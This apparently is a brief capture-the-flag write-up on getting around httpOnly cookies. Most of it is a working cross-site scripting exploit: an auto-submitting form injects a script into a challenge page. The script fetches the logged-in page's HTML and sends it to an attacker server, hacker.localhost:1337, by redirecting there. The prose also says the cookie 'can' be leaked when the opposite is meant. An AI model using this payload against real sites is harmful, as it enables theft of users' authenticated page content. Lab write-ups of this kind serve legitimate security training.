

# Bypass httpOnly

Since httpOnly is set we can leak cookie using javascript

but we can leak the html page where the flag is present.

```html
<html>

	<h1> hello</h1>
	<form id ="form" action="http://challenge.localhost/ephemeral" method="GET">
		<input name="msg" type="hidden" value="<script>(async() =>{const html= await (await fetch('http://challenge.localhost/')).text();document.location = 'http://hacker.localhost:1337/'+ html})()</script>">
	</form>
	<script>
    		document.getElementById('form').submit();
	</script>
</html>

```
using an aysnc function to send the page url endcoded into our server then decode it using any url decoder.



